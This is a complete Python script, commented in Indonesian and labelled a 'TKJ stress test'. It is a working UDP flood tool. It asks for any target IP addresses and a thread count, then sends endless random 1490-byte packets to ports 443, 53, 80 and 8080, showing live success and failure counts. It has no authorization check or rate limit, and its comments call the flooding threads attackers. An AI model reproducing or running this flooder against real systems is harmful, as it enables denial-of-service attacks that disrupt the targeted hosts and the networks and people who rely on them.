import socket
import random
import threading
import sys
import time

# Statistik Global
berhasil = 0
gagal = 0
lock = threading.Lock() # Biar hitungan tidak tabrakan antar thread

bytes_data = random._urandom(1490)
target_ports = [443, 53, 80, 8080]

def flood(ip):
    global berhasil, gagal
    s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    # Set timeout biar script tidak nge-hang kalau network macet
    s.settimeout(1)
    
    while True:
        try:
            port = random.choice(target_ports)
            s.sendto(bytes_data, (ip, port))
            with lock:
                berhasil += 1
        except Exception:
            with lock:
                gagal += 1

def monitor():
    while True:
        # Menampilkan status setiap 1 detik
        time.sleep(1)
        with lock:
            print(f"\r[+] Berhasil: {berhasil} | [-] Gagal: {gagal}", end="")

print("====================================")
print("   TKJ STRESS TEST WITH MONITOR    ")
print("====================================")

ips_input = input("Masukkan IP Target (pisahkan dengan koma): ")
targets = [ip.strip() for ip in ips_input.split(",")]
thread_per_ip = int(input("Thread per IP: "))

# Jalankan Thread Monitoring
threading.Thread(target=monitor, daemon=True).start()

# Jalankan Thread Penyerang
for ip in targets:
    for i in range(thread_per_ip):
        t = threading.Thread(target=flood, args=(ip,))
        t.daemon = True
        t.start()

try:
    while True:
        time.sleep(1)
except KeyboardInterrupt:
    print(f"\n\n[!] Selesai. Total Berhasil: {berhasil}, Total Gagal: {gagal}")
    sys.exit()

